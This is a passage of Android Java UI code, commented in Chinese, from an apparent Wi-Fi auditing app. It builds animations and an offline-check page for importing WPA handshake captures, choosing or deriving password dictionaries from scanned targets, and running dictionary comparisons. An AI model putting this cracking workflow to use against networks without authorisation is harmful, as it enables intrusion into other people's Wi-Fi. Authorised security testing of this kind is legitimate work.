     * 不改任何布局，扫一眼就知道后台还在咬。
     */
    private void setRunPulse(boolean on) {
        try {
            if (on) {
                if (runPulse != null || stateBig == null) return;
                // 尊重系统动画缩放：关动画时干脆不呼吸（本方法会被周期性调用）
                if (fxMul() <= 0f) return;
                runPulse = ObjectAnimator.ofFloat(stateBig, "alpha", 1f, 0.42f);
                runPulse.setDuration(fxDur(780L));
                runPulse.setRepeatCount(ValueAnimator.INFINITE);
                runPulse.setRepeatMode(ValueAnimator.REVERSE);
                runPulse.setInterpolator(
                        new android.view.animation.AccelerateDecelerateInterpolator());
                runPulse.start();
            } else {
                if (runPulse != null) {
                    runPulse.cancel();
                    runPulse = null;
                }
                if (stateBig != null) stateBig.setAlpha(1f);
            }
        } catch (Throwable ignored) {}
    }

    /** 每个页面各自只演一次。 */
    private final boolean[] assemblePlayed = new boolean[6];
    private AssembleOverlay assembleOverlay;

    /**
     * 系统「动画程序时长缩放」的倒数：0.5× → 2.0、1.0× → 1.0、关动画 → 0。
     *
     * <p>为什么需要它：{@code ViewPropertyAnimator} 的时长会被这个缩放除一遍，
     * 而特效里的「标记」（四角锁定框 / 光带 / 火花）是按墙上时间画的 ——
     * 两边不同步时，用户在 0.5× 下看到的就是"标记还没结束、卡片已经弹完"。
     * 把墙上时间也乘上这个系数，两者重新对齐，特效始终按**设计速度**播。
     */
    private float fxMul() {
        try {
            float s = android.provider.Settings.Global.getFloat(getContentResolver(),
                    android.provider.Settings.Global.ANIMATOR_DURATION_SCALE, 1f);
            if (s < 0.1f) return 0f;            // 用户把动画关了：特效一律不播
            if (s > 2f) s = 2f;
            return 1f / s;
        } catch (Throwable t) {
            return 1f;
        }
    }

    /** 设计时长 → 实际时长。 */
    private long fxDur(long ms) {
        float m = fxMul();
        if (m <= 0f) return 0L;
        return Math.max(40L, (long) (ms * m));
    }

    /** 时间轴（毫秒，相对开演）。 */
    private static final long AS_BAND = 120L, AS_BAND_DUR = 880L;
    private static final long AS_CARD = 430L, AS_CARD_STEP = 95L, AS_CARD_DUR = 460L;

    /**
     * 某页的「铠甲合体」入场。五个页面共用同一套：光带扫描 + 卡片拼合。
     * 页签「卡扣」只在冷启动那张页演一次（index 0），免得每切一页页签都抖。
     */
    private void playPageAssemble(int index) {
        // 只有冷启动那张页演入场（用户要求：其他页面点进去**不要**特效，
        // 特效集中到单独控件的持续输出上 —— 见 setRunPulse / flashLastLine）。
        if (index != 0) return;
        if (index < 0 || index >= assemblePlayed.length) return;
        if (assemblePlayed[index]) return;
        assemblePlayed[index] = true;
        try {
            if (fxMul() <= 0f) return;                 // 系统关了动画：不播
            final LinearLayout page = pageOf(index);
            if (page == null) return;
            ViewGroup holder = findViewById(android.R.id.content);
            if (holder == null) return;

            java.util.List<View> cards = new java.util.ArrayList<>();
            for (int i = 0; i < page.getChildCount() && cards.size() < 5; i++) {
                View v = page.getChildAt(i);
                // 只挑卡片（页面上真正的"装甲块"）：小节标题是 TextView，跳过
                if (v instanceof LinearLayout) cards.add(v);
            }
            if (cards.isEmpty()) return;

            java.util.List<View> tabs = new java.util.ArrayList<>();
            if (index == 0) {
                View[] all = {tabObserve, tabAudit, tabConnect, tabWps, tabExploit, tabSettings};
                for (View t : all) if (t != null) tabs.add(t);
            }

            assembleOverlay = new AssembleOverlay(this, cards, tabs);
            holder.addView(assembleOverlay, new FrameLayout.LayoutParams(
                    ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.MATCH_PARENT));
            assembleOverlay.start();
            // 兜底：无论发生什么，时间一到一定复位并摘掉
            page.postDelayed(this::endAssemble, fxDur(2600L));
        } catch (Throwable t) {
            endAssemble();
        }
    }

    private LinearLayout pageOf(int index) {
        switch (index) {
            case 0: return pageObserve;
            case 1: return pageAudit;
            case 2: return pageConnect;
            case 3: return pageWps;
            case 4: return pageExploit;
            default: return pageSettings;
        }
    }

    /** 收工：复位所有被改过的属性并摘掉覆盖层（幂等，可随时被触摸提前调用）。 */
    private void endAssemble() {
        final AssembleOverlay ov = assembleOverlay;
        assembleOverlay = null;
        try {
            if (ov != null) {
                for (View v : ov.cards) resetTransform(v);
                for (View v : ov.tabs) resetTransform(v);
                ViewGroup p = (ViewGroup) ov.getParent();
                if (p != null) p.removeView(ov);
            }
        } catch (Throwable ignored) {}
    }

    private void resetTransform(View v) {
        try {
            v.animate().cancel();
            v.setAlpha(1f);
            v.setScaleX(1f);
            v.setScaleY(1f);
            v.setRotation(0f);
            v.setTranslationX(0f);
        } catch (Throwable ignored) {}
    }

    /** 一块卡「插」到位：缩放 + 倾角 + 偏移 → 归位，末尾补一次极小的回弹。 */
    private void assembleCard(final View v, int dir) {
        try {
            v.setScaleX(0.92f);
            v.setScaleY(0.92f);
            v.setRotation(dir * 2.0f);
            v.setTranslationX(dir * px(16));
            v.setAlpha(0f);
            v.animate().alpha(1f).scaleX(1f).scaleY(1f).rotation(0f).translationX(0f)
                    .setDuration(fxDur(AS_CARD_DUR))
                    .setInterpolator(new android.view.animation.DecelerateInterpolator(1.7f))
                    .withEndAction(() -> {
                        try {
                            v.animate().scaleX(1.012f).scaleY(1.012f).setDuration(fxDur(80L))
                                    .withEndAction(() -> {
                                        try { v.setScaleX(1f); v.setScaleY(1f); }
                                        catch (Throwable ignored) {}
                                    }).start();
                        } catch (Throwable ignored) {}
                    })
                    .start();
        } catch (Throwable ignored) {
            resetTransform(v);
        }
    }

    /** 一个页签「扣」进底座。 */
    private void lockTab(View v) {
        try {
            v.setScaleX(1.18f);
            v.setScaleY(1.18f);
            v.setAlpha(0.40f);
            v.animate().scaleX(1f).scaleY(1f).alpha(1f).setDuration(fxDur(190L))
                    .setInterpolator(new android.view.animation.OvershootInterpolator(3.4f))
                    .start();
        } catch (Throwable ignored) {
            resetTransform(v);
        }
    }

    /**
     * 覆盖层：只负责画「标记」类的特效 —— 光带、四角锁定框、锁定环、页签火花。
     * 不消费触摸（返回 false），所以点哪还是点哪。
     */
    private final class AssembleOverlay extends View {

        final java.util.List<View> cards;
        final java.util.List<View> tabs;
        private long t0;
        private final boolean[] cardDone;
        private final boolean[] tabDone;
        private final int[] loc = new int[2];
        private final int[] myLoc = new int[2];
        private final Paint p = new Paint(Paint.ANTI_ALIAS_FLAG);
        private final RectF rc = new RectF();
        private android.graphics.LinearGradient band;
        private float bandH = -1f;

        AssembleOverlay(Context c, java.util.List<View> cards, java.util.List<View> tabs) {
            super(c);
            this.cards = cards;
            this.tabs = tabs;
            this.cardDone = new boolean[cards.size()];
            this.tabDone = new boolean[tabs.size()];
            setClickable(true);
        }

        void start() {
            t0 = SystemClock.uptimeMillis();
            postInvalidateOnAnimation();
        }

        /** 长按/点击都放行；**按下即收工**（不留"必须看完"）。 */
        @Override
        public boolean onTouchEvent(android.view.MotionEvent e) {
            if (e != null && e.getActionMasked() == android.view.MotionEvent.ACTION_DOWN
                    && SystemClock.uptimeMillis() - t0 > 250L) {
                endAssemble();
            }
            return false;   // 不消费：这一下照样点到下面的控件
        }

        /** 把子视图的屏幕位置换算到本覆盖层的坐标系。 */
        private void rectOf(View v, RectF out) {
            try {
                getLocationOnScreen(myLoc);
                v.getLocationOnScreen(loc);
                out.set(loc[0] - myLoc[0], loc[1] - myLoc[1],
                        loc[0] - myLoc[0] + v.getWidth(), loc[1] - myLoc[1] + v.getHeight());
            } catch (Throwable t) {
                out.set(0, 0, 0, 0);
            }
        }

        @Override
        protected void onDraw(Canvas cv) {
            final float w = getWidth(), h = getHeight();
            if (w <= 0 || h <= 0) return;
            // 时间轴走"设计时间"：墙上时间乘 1/scale，才能与上面那些
            // 已经按 scale 换算过时长的视图动画对齐（0.5× 下两边不同步会很难看）。
            final long el = (long) ((SystemClock.uptimeMillis() - t0) * fxMul());
            if (fxMul() <= 0f) { endAssemble(); return; }
            final float d = getResources().getDisplayMetrics().density;

            // ── B 充能扫描：一条琥珀光带自上而下（渐变在本地坐标系建一次，靠 translate 移动）
            {
                float bp = (el - AS_BAND) / (float) AS_BAND_DUR;
                if (bp > -0.05f && bp < 1.12f) {
                    float y = h * bp;
                    float bh = 58f * d;
                    float a = bp < 0.12f ? (bp + 0.05f) / 0.17f
                            : (bp > 0.88f ? (1.12f - bp) / 0.24f : 1f);
                    if (a > 0.004f) {
                        if (band == null || Math.abs(bh - bandH) > 1f) {
                            bandH = bh;
                            band = new android.graphics.LinearGradient(0, -bh, 0, bh,
                                    new int[]{0x00FFB800, 0x2EFFB800, 0xCCFFF3C4, 0x26FFB800, 0x00FFB800},
                                    new float[]{0f, 0.55f, 0.82f, 0.94f, 1f},
                                    android.graphics.Shader.TileMode.CLAMP);
                        }
                        p.setStyle(Paint.Style.FILL);
                        p.setShader(band);
                        p.setAlpha((int) (255 * Math.max(0f, Math.min(1f, a))));
                        int save = cv.save();
                        cv.translate(0, y - bh);
                        cv.drawRect(0, -bh, w, bh, p);
                        cv.restoreToCount(save);
                        p.setShader(null);
                        // 前沿亮线
                        p.setColor(0xFFFFFFFF);
                        p.setAlpha((int) (255 * 0.55f * a));
                        cv.drawRect(0, y - 1.5f * d, w, y + 1.5f * d, p);
                    }
                }
            }

            // ── A 每块卡：到点就起动画，并画四角锁定框 + 一道向外扩的锁定环
            for (int i = 0; i < cards.size(); i++) {
                View v = cards.get(i);
                long st = AS_CARD + i * AS_CARD_STEP;
                if (!cardDone[i] && el >= st) {
                    cardDone[i] = true;
                    assembleCard(v, (i % 2 == 0) ? -1 : 1);
                }
                float pr = (el - st) / (float) AS_CARD_DUR;
                if (pr <= 0f || pr >= 1.25f) continue;
                rectOf(v, rc);
                if (rc.width() <= 0) continue;
                float in = Math.min(1f, pr / 0.18f);
                float out = pr < 0.72f ? 1f : Math.max(0f, 1f - (pr - 0.72f) / 0.5f);
                float a = in * out;
                if (a <= 0.01f) continue;
                float len = 17f * d, th = 2.6f * d, off = 7f * d;
                p.setStyle(Paint.Style.STROKE);
                p.setStrokeCap(Paint.Cap.ROUND);
                p.setStrokeWidth(th);
                p.setColor(AmberTheme.ACCENT_SOFT);
                p.setAlpha((int) (255 * 0.95f * a));
                float l = rc.left - off, t = rc.top - off, r = rc.right + off, b = rc.bottom + off;
                // 四角「锁定框」
                cv.drawLine(l, t, l + len, t, p);
                cv.drawLine(l, t, l, t + len, p);
                cv.drawLine(r, t, r - len, t, p);
                cv.drawLine(r, t, r, t + len, p);
                cv.drawLine(l, b, l + len, b, p);
                cv.drawLine(l, b, l, b - len, p);
                cv.drawLine(r, b, r - len, b, p);
                cv.drawLine(r, b, r, b - len, p);
                // 锁定环：向外扩一圈然后消散
                float grow = 10f * d * (1f - out);
                p.setStrokeWidth(2.0f * d);
                p.setColor(AmberTheme.ACCENT);
                p.setAlpha((int) (255 * 0.55f * out));
                rc.inset(-off - grow, -off - grow);
                cv.drawRoundRect(rc, AmberTheme.RADIUS_CARD * d, AmberTheme.RADIUS_CARD * d, p);
            }

            // ── C 页签：依次扣进底座，底边溅一道火花
            long tabStart = AS_CARD + cards.size() * AS_CARD_STEP + 260L;
            for (int i = 0; i < tabs.size(); i++) {
                View v = tabs.get(i);
                long st = tabStart + i * 70L;
                if (!tabDone[i] && el >= st) {
                    tabDone[i] = true;
                    lockTab(v);
                }
                float pr = (el - st) / 260f;
                if (pr <= 0f || pr >= 1f) continue;
                rectOf(v, rc);
                if (rc.width() <= 0) continue;
                float a = 1f - pr;
                p.setStyle(Paint.Style.STROKE);
                p.setStrokeCap(Paint.Cap.ROUND);
                p.setStrokeWidth(3.0f * d * (1f - 0.6f * pr));
                p.setColor(0xFFFFFFFF);
                p.setAlpha((int) (255 * 0.85f * a));
                float cxm = (rc.left + rc.right) / 2f;
                float span = rc.width() * 0.5f * (0.5f + pr);
                cv.drawLine(cxm - span, rc.bottom, cxm + span, rc.bottom, p);
                p.setColor(AmberTheme.ACCENT_SOFT);
                p.setAlpha((int) (255 * 0.5f * a));
                cv.drawLine(cxm - span * 1.35f, rc.bottom + 3f * d,
                        cxm + span * 1.35f, rc.bottom + 3f * d, p);
            }

            boolean done = el > tabStart + tabs.size() * 70L + 300L;
            if (!done) postInvalidateOnAnimation();
            else endAssemble();
        }
    }

    // ---------------- 审计页 ----------------

    /**
     * 审计页 —— 1.9.45 重做：四个区块，说明全部收进「?」。
     *
     * <h3>为什么又改（真机反馈原话）</h3>
     * 上一版把「离线校验是什么」「材料为什么这样判断」等整段说明直接铺在页面上，
     * 每个区块前面都顶一块灰底长文；材料还拆成「① 导入」「② 诊断」两张卡，
     * 每条材料再配两条整行大按钮（展开详情 / 选这条做离线校验）。
     * 结果是：页面很长、到处是按钮，用户仍然不知道「我现在该点哪」。
     *
     * <h3>现在</h3>
     * <pre>
     *   顶部卡   离线校验 + [?] + 四步状态条 + 五行现状
     *   ① 材料   摘要一行 + 材料列表（整行可点 = 选中并展开）+ 导入/更换 + 清除
     *   ② 字典   名称 · 条数 · 指纹 + 更换 / 按目标派生 / 按材料 SSID / 字典工具
     *   ③ 校验   摘要 + 进度条 + 阻断原因 + 开始 / 停止
     *   ④ 结果   状态 + 「与当前选择一致吗」+ 字段 + 命中块
     *   运行记录 / 口令强度评估 / 恢复状态（默认折叠）
     * </pre>
     * 页面上**不再有任何整段说明** —— 全部在「?」里，按「怎么用 → 概念 →
     * 状态含义 → 边界」分节。条数、指纹、耗时、实时进度这些**细节照旧显示**。
     */
    private void buildAuditTab() {
        if (radar != null) radar.stopSpin();
        pageAudit.removeAllViews();

        lastVerdict = io.github.wlmosv_png.wpaforge.OfflineRunStore.load(this);
        // 盘上存过内容却解不开 —— 必须和"从没跑过"分开说，否则用户以为结果凭空消失。
        verdictLoadFailed = !lastVerdict.hasResult()
                && io.github.wlmosv_png.wpaforge.OfflineRunStore.lastDecodeFailed(this);
        restoreDictIfPossible();

        // ================= 顶部：标题 + ? + 四步状态条 + 现状 =================
        LinearLayout topCard = AmberTheme.card(this, dp, AmberTheme.RADIUS_CARD);

        LinearLayout topRow = new LinearLayout(this);
        topRow.setOrientation(LinearLayout.HORIZONTAL);
        topRow.setGravity(Gravity.CENTER_VERTICAL);

        TextView topTitle = new TextView(this);
        topTitle.setText(L.s("离线校验", "Offline check"));
        topTitle.setTextSize(AmberTheme.FS_TITLE);
        topTitle.setTextColor(TEXT);
        topTitle.setTypeface(Typeface.create("sans-serif-medium", Typeface.NORMAL));
        topRow.addView(topTitle, new LinearLayout.LayoutParams(0,
                ViewGroup.LayoutParams.WRAP_CONTENT, 1f));

        // 「?」说明入口：与破解页同一个做法（弱底小图标、放在第一张卡的顶行最右）。
        // 说明是「查询」，不是操作，所以不占主按钮的位置，也不铺在页面上。
        ImageView help = new ImageView(this);
        help.setImageDrawable(io.github.wlmosv_png.wpaforge.ui.DictIcons.sized(
                io.github.wlmosv_png.wpaforge.ui.DictIcons.Kind.HELP,
                AmberTheme.ACCENT, dp, 20f));
        help.setContentDescription(L.s("说明", "Help"));
        help.setPadding(px(9), px(9), px(9), px(9));
        help.setBackground(roundBg(AmberTheme.CARD_3, AmberTheme.RADIUS_CHIP));
        help.setLayoutParams(new LinearLayout.LayoutParams(px(38), px(38)));
        help.setOnClickListener(v -> showAuditHelp());
        topRow.addView(help);
        topCard.addView(topRow);

        auditFlowStrip = new LinearLayout(this);
        auditFlowStrip.setOrientation(LinearLayout.HORIZONTAL);
        topCard.addView(auditFlowStrip, topGap(12));

        auditOverviewBox = new LinearLayout(this);
        auditOverviewBox.setOrientation(LinearLayout.VERTICAL);
        topCard.addView(auditOverviewBox, topGap(14));
        auditStepCards[0] = topCard;
        pageAudit.addView(topCard);

        // ================= ① 材料 =================
        pageAudit.addView(sectionLabel(L.s("① 握手材料", "① Handshake material")));
        LinearLayout matCard = AmberTheme.card(this, dp, AmberTheme.RADIUS_CARD);

        auditImportBtn = AmberTheme.action(this, dp,
                L.s("导入材料（.hc22000 / .22000）",
                        "Import material (.hc22000 / .22000)"), AmberTheme.BTN_PRIMARY);
        auditImportBtn.setOnClickListener(v -> showOfflinePicker());
        matCard.addView(auditImportBtn);

        auditMatBox = new LinearLayout(this);
        auditMatBox.setOrientation(LinearLayout.VERTICAL);
        matCard.addView(auditMatBox, topGap(10));

        auditDiagBox = new LinearLayout(this);
        auditDiagBox.setOrientation(LinearLayout.VERTICAL);
        matCard.addView(auditDiagBox, topGap(8));

        auditClearMatBtn = rowAction(L.s("清除材料（回到未导入）", "Clear material"));
        auditClearMatBtn.setOnClickListener(v -> clearMaterialAction());
        matCard.addView(groupDivider(10));
        matCard.addView(auditClearMatBtn);
        auditStepCards[1] = matCard;
        pageAudit.addView(matCard);

        // ================= ② 字典 =================
        pageAudit.addView(sectionLabel(L.s("② 候选口令字典", "② Candidate dictionary")));
        LinearLayout dictCard = AmberTheme.card(this, dp, AmberTheme.RADIUS_CARD);
        auditDictBox = new LinearLayout(this);
        auditDictBox.setOrientation(LinearLayout.VERTICAL);
        dictCard.addView(auditDictBox);

        // 空字典时的直达入口。新用户的第一个状态就是"我没有字典"，
        // 而「字典管理」原来埋在第 4 行、名字还叫「字典工具」——
        // 连提示语里写的「去字典管理」都对不上，等于没有入口。
        auditDictEmptyCta = new LinearLayout(this);
        auditDictEmptyCta.setOrientation(LinearLayout.VERTICAL);
        dictCard.addView(auditDictEmptyCta, topGap(12));

        // ① 字典管理放第一行：新建 / 导入 / 清理都在里面，用词与提示语一致。
        // 英文别写全括号三项 —— 真机实测被挤出屏幕只剩 19px。
        // 三项内容在管理页里本来就有，按钮上不需要复述。
        Button dManage = rowAction(L.s("字典管理（新建 / 导入 / 清理）",
                "Manage dictionaries"));
        dManage.setTextColor(ACCENT);
        dManage.setOnClickListener(v -> openDictManager());
        dictCard.addView(groupDivider(10));
        dictCard.addView(dManage);

        // ② 从已有的里挑一本（最常用的动作）
        auditChangeDictBtn = rowAction(L.s("更换字典（从已有的里挑一本）",
                "Change dictionary"));
        auditChangeDictBtn.setOnClickListener(v -> showDictPicker());
        dictCard.addView(groupDivider(2));
        dictCard.addView(auditChangeDictBtn);

        // ③ 现场派生
        Button d2 = rowAction(L.s("按目标派生（选一个扫描到的网络）",
                "Derive from a scanned target"));
        d2.setOnClickListener(v -> pickTargetForDerive(true));
        dictCard.addView(groupDivider(2));
        dictCard.addView(d2);

        auditDeriveMat = rowAction("");
        auditDeriveMat.setOnClickListener(v -> confirmDeriveFromMaterial());
        dictCard.addView(groupDivider(2));
        dictCard.addView(auditDeriveMat);

        // ④ 兜底：一键造一本通用字典
        Button d3 = rowAction(L.s("内置生成器（快速造一本通用字典）",
                "Built-in generator (quick generic list)"));
        d3.setOnClickListener(v -> buildGenericDictFromAudit());
        dictCard.addView(groupDivider(2));
        dictCard.addView(d3);
        auditStepCards[2] = dictCard;
        pageAudit.addView(dictCard);

        // ================= ③ 开始校验 =================
        pageAudit.addView(sectionLabel(L.s("③ 开始离线校验", "③ Run the offline check")));
        LinearLayout runCard = AmberTheme.card(this, dp, AmberTheme.RADIUS_CARD);

        auditRunBox = new LinearLayout(this);
        auditRunBox.setOrientation(LinearLayout.VERTICAL);
        runCard.addView(auditRunBox);

        auditInflightBox = new LinearLayout(this);
        auditInflightBox.setOrientation(LinearLayout.VERTICAL);
        auditInflightBox.setVisibility(View.GONE);
        runCard.addView(auditInflightBox, topGap(12));

        auditProgress = new io.github.wlmosv_png.wpaforge.ui.ThinProgress(this);
        auditProgress.setVisibility(View.GONE);
        runCard.addView(auditProgress, topGap(12));

        auditBlocker = new TextView(this);
        auditBlocker.setTextSize(AmberTheme.FS_SMALL);
        auditBlocker.setLineSpacing(px(4), 1f);
        auditBlocker.setBackground(roundBgStatic(AmberTheme.SUNKEN, AmberTheme.RADIUS_CHIP));
        auditBlocker.setPadding(px(13), px(11), px(13), px(11));
        runCard.addView(auditBlocker, topGap(10));

        auditStartBtn = AmberTheme.action(this, dp,
                L.s("开始离线校验", "Run the offline check"), AmberTheme.BTN_PRIMARY);
        auditStartBtn.setOnClickListener(v -> startOfflineRun());
        runCard.addView(auditStartBtn, topGap(10));

        auditStopBtn = AmberTheme.action(this, dp,
                L.s("停止比对   \u25a0", "Stop   \u25a0"), AmberTheme.BTN_DANGER);
        auditStopBtn.setOnClickListener(v -> stopOfflineRun());
        runCard.addView(auditStopBtn, topGap(6));
        auditStepCards[3] = runCard;
        pageAudit.addView(runCard);

        // ================= ④ 结果 =================
        pageAudit.addView(sectionLabel(L.s("④ 离线校验结果", "④ Offline check result")));
        LinearLayout resultCard = AmberTheme.card(this, dp, AmberTheme.RADIUS_CARD);
        offResult = new LinearLayout(this);
        offResult.setOrientation(LinearLayout.VERTICAL);
        resultCard.addView(offResult);
        pageAudit.addView(resultCard);

        // ================= 运行记录 =================
        pageAudit.addView(sectionLabel(L.s("运行记录", "Run records")));
        LinearLayout logCard = AmberTheme.card(this, dp, AmberTheme.RADIUS_CARD);
        auditChanStrip = new LinearLayout(this);
        auditChanStrip.setOrientation(LinearLayout.HORIZONTAL);
        logCard.addView(auditChanStrip);

        auditRecBox = new LinearLayout(this);
        auditRecBox.setOrientation(LinearLayout.VERTICAL);
        auditRecBox.setPadding(px(12), px(12), px(12), px(12));
        auditLogScroll = new ScrollView(this);
        auditLogScroll.setBackground(roundBgStatic(AmberTheme.TERM_BG, AmberTheme.RADIUS_CHIP));
        auditLogScroll.addView(auditRecBox);
        LinearLayout.LayoutParams alp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, px(160));
        alp.topMargin = px(10);
        logCard.addView(auditLogScroll, alp);

        Button clearChan = rowAction(L.s("清空本频道记录", "Clear this channel"));
        clearChan.setOnClickListener(v -> {
            runLog.clearChannel(logChannel);
            renderChannelRecords();
            Toast.makeText(this, L.s("已清空本频道（结果卡与正在跑的任务不受影响）",
                            "Channel cleared (result card and running task untouched)"),
                    Toast.LENGTH_SHORT).show();
        });
        logCard.addView(groupDivider(10));
        logCard.addView(clearChan);
        pageAudit.addView(logCard);

        // ================= 口令强度评估（与离线校验分开） =================
        pageAudit.addView(sectionLabel(L.s("口令强度评估", "Passphrase strength")));
        LinearLayout checkCard = AmberTheme.card(this, dp, AmberTheme.RADIUS_CARD);

        LinearLayout inputRow = new LinearLayout(this);
        inputRow.setOrientation(LinearLayout.HORIZONTAL);
        inputRow.setGravity(Gravity.CENTER_VERTICAL);

        EditText input = new EditText(this);
        input.setHint(L.s("口令", "Passphrase"));
        input.setTextColor(TEXT);
        input.setHintTextColor(AmberTheme.TEXT_FAINT);
        input.setTextSize(AmberTheme.FS_STATE);
        input.setSingleLine(true);
        input.setBackground(roundBgStatic(AmberTheme.SUNKEN, AmberTheme.RADIUS_CHIP));
        input.setPadding(px(14), px(12), px(14), px(12));
        inputRow.addView(input, new LinearLayout.LayoutParams(0,
                ViewGroup.LayoutParams.WRAP_CONTENT, 1f));

        Button check = AmberTheme.action(this, dp, L.s("评估", "Check"), AmberTheme.BTN_PRIMARY);
        LinearLayout.LayoutParams cklp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.WRAP_CONTENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        cklp.leftMargin = px(10);
        inputRow.addView(check, cklp);
        checkCard.addView(inputRow);

        final TextView checkResult = new TextView(this);
        checkResult.setTextSize(AmberTheme.FS_BODY);
        checkResult.setTextColor(TEXT_DIM);
        checkResult.setLineSpacing(px(4), 1f);
        checkResult.setVisibility(View.GONE);
        checkCard.addView(checkResult, topGap(10));

        check.setOnClickListener(v -> {
            String pw = input.getText().toString();
            if (pw.isEmpty()) return;
            long rank = AuditEngine.rankOf(currentDict, pw);
            String masked = io.github.wlmosv_png.wpaforge.ui.Redact.pw(pw);
            String dn = dictNameNow();
            long dn2 = dictCount();
            if (rank > 0) {
                checkResult.setText(L.f("命中: 在字典第 %d 位 —— 弱口令",
                        "Hit: rank %d - weak passphrase", rank));
                checkResult.setTextColor(AmberTheme.WARN);
                strengthLine(io.github.wlmosv_png.wpaforge.audit.RunLog.Kind.WARN, masked,
                        L.s("在第 ", "at rank ") + rank + L.s(" 位（弱口令）", " (weak)"),
                        L.f("口令（已脱敏）: %s\n在「%s」中第 %d 位（共 %d 条）",
                                "Passphrase (masked): %s\nRank %d of %d in \"%s\"",
                                masked, dn, rank, dn2));
            } else {
                checkResult.setText(L.s("未命中: 不在当前字典里",
                        "Not in the current dictionary"));
                checkResult.setTextColor(AmberTheme.OK);
                strengthLine(io.github.wlmosv_png.wpaforge.audit.RunLog.Kind.OK, masked,
                        L.s("不在字典中", "not in dictionary"),
                        L.f("口令（已脱敏）: %s\n不在「%s」中（共 %d 条）",
                                "Passphrase (masked): %s\nNot in \"%s\" (%d entries)",
                                masked, dn, dn2));
            }
            checkResult.setVisibility(View.VISIBLE);
        });

        strengthRecBox = new LinearLayout(this);
        strengthRecBox.setOrientation(LinearLayout.VERTICAL);
        strengthRecBox.setPadding(px(12), px(12), px(12), px(12));
        strengthLogScroll = new ScrollView(this);
        strengthLogScroll.setBackground(roundBgStatic(AmberTheme.TERM_BG, AmberTheme.RADIUS_CHIP));
        strengthLogScroll.addView(strengthRecBox);
        LinearLayout.LayoutParams slp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, px(104));
        slp.topMargin = px(10);
        checkCard.addView(strengthLogScroll, slp);

        Button clearStrength = rowAction(L.s("清空强度记录", "Clear strength log"));
        clearStrength.setOnClickListener(v -> {
            runLog.strength.clear();
            renderStrengthLog();
        });
        checkCard.addView(groupDivider(10));
        checkCard.addView(clearStrength);
        pageAudit.addView(checkCard);

        // ================= 恢复状态（默认折叠） =================
        pageAudit.addView(sectionLabel(L.s("恢复状态", "Restore state")));
        restoreCard = AmberTheme.card(this, dp, AmberTheme.RADIUS_CARD);
        restoreSummary = new TextView(this);
        restoreSummary.setTextSize(AmberTheme.FS_BODY);
        restoreSummary.setTextColor(TEXT_DIM);
        restoreSummary.setLineSpacing(px(4), 1f);
        restoreCard.addView(restoreSummary);

        restoreList = new LinearLayout(this);
        restoreList.setOrientation(LinearLayout.VERTICAL);
        restoreList.setVisibility(View.GONE);
        restoreCard.addView(restoreList, topGap(8));

        final Button restoreToggle = rowActionPlain(L.s("展开详情   \u2304", "Expand   \u2304"));
        restoreToggle.setOnClickListener(v -> {
            boolean open = restoreList.getVisibility() != View.VISIBLE;
            restoreList.setVisibility(open ? View.VISIBLE : View.GONE);
            restoreToggle.setText(L.s(open ? "收起详情   \u2303" : "展开详情   \u2304",
                    open ? "Collapse   \u2303" : "Expand   \u2304"));
        });
        restoreCard.addView(groupDivider(10));
        restoreCard.addView(restoreToggle);
        pageAudit.addView(restoreCard);

        // ---- 一次性渲染 ----
        refreshRestoreCard();
        renderAudit();
        renderOfflineVerdict();
        renderChannelRecords();
        renderStrengthLog();
    }


    // ---------------------------------------------------------------- 审计页渲染

    /** 全部动态区一次性刷新（状态变了就调它，不重建整个页面）。 */
    private void renderAudit() {
        renderAuditFlow();
        refreshAuditOverview();
        renderMaterialCard();
        renderDictCard();
        renderRunCard();
    }


    /** 四步状态条：一眼看出「做到哪一步、下一步是什么」。 */
    private void renderAuditFlow() {
        if (auditFlowStrip == null) return;
        auditFlowStrip.removeAllViews();
        io.github.wlmosv_png.wpaforge.audit.AuditWorkflow.StepInfo[] steps =
                workbench.steps(lastVerdict.hasResult());
        String[] marks = {"\u2460", "\u2461", "\u2462", "\u2463"};
        for (int i = 0; i < steps.length; i++) {
            final int idx = i;
            TextView chip = new TextView(this);
            chip.setText(marks[i] + " " + shortStepName(steps[i].step));
            chip.setTextSize(AmberTheme.FS_MICRO);
            chip.setGravity(Gravity.CENTER);
            chip.setSingleLine(true);
            chip.setPadding(px(4), px(8), px(4), px(8));
            int fg, bg;
            switch (steps[i].state) {
                case DONE:    fg = AmberTheme.OK;          bg = AmberTheme.OK_BG; break;
                case READY:   fg = ON_ACCENT;              bg = ACCENT; break;
                case ACTIVE:  fg = ON_ACCENT;              bg = AmberTheme.ACCENT_MID; break;
                case BLOCKED: fg = AmberTheme.DANGER;      bg = AmberTheme.DANGER_BG; break;
                default:      fg = AmberTheme.TEXT_FAINT;  bg = AmberTheme.CARD_2; break;
            }
            chip.setTextColor(fg);
            chip.setBackground(roundBgStatic(bg, AmberTheme.RADIUS_CHIP));
            chip.setOnClickListener(v -> scrollToAuditStep(idx));
            LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(
                    0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f);
            if (i > 0) lp.leftMargin = px(5);
            auditFlowStrip.addView(chip, lp);
        }
    }

    /** 状态条上的短标签（只在这里用，所以不放进工作台）。 */
    private String shortStepName(io.github.wlmosv_png.wpaforge.audit.AuditWorkflow.Step s) {
        switch (s) {
            case MATERIAL: return L.s("材料", "Material");
            case DICT:     return L.s("字典", "Dictionary");
            case RUN:      return L.s("校验", "Run");
            default:       return L.s("结果", "Result");
        }
    }


    /** 点状态条跳到对应步骤卡片。 */
    private void scrollToAuditStep(int index) {
        if (index < 0 || index >= auditStepCards.length) return;
        View v = auditStepCards[index];
        if (v == null || mainScroll == null) return;
        final int y = Math.max(0, v.getTop() + pageAudit.getTop() - px(8));
        mainScroll.smoothScrollTo(0, y);
    }

    /** 审计总览：状态 / 字典 / 材料 / 最近结果 / 待处理。 */
    private void refreshAuditOverview() {
        if (auditOverviewBox == null) return;
        auditOverviewBox.removeAllViews();
        int pending = 0;
        try {
            pending = io.github.wlmosv_png.wpaforge.audit.RestoreAdmin.pendingCount();
        } catch (Throwable ignored) {
        }
        java.util.List<io.github.wlmosv_png.wpaforge.audit.AuditWorkflow.Row> rows =
                workbench.overview(lastVerdict, pending);
        for (int i = 0; i < rows.size(); i++) {
            io.github.wlmosv_png.wpaforge.audit.AuditWorkflow.Row r = rows.get(i);
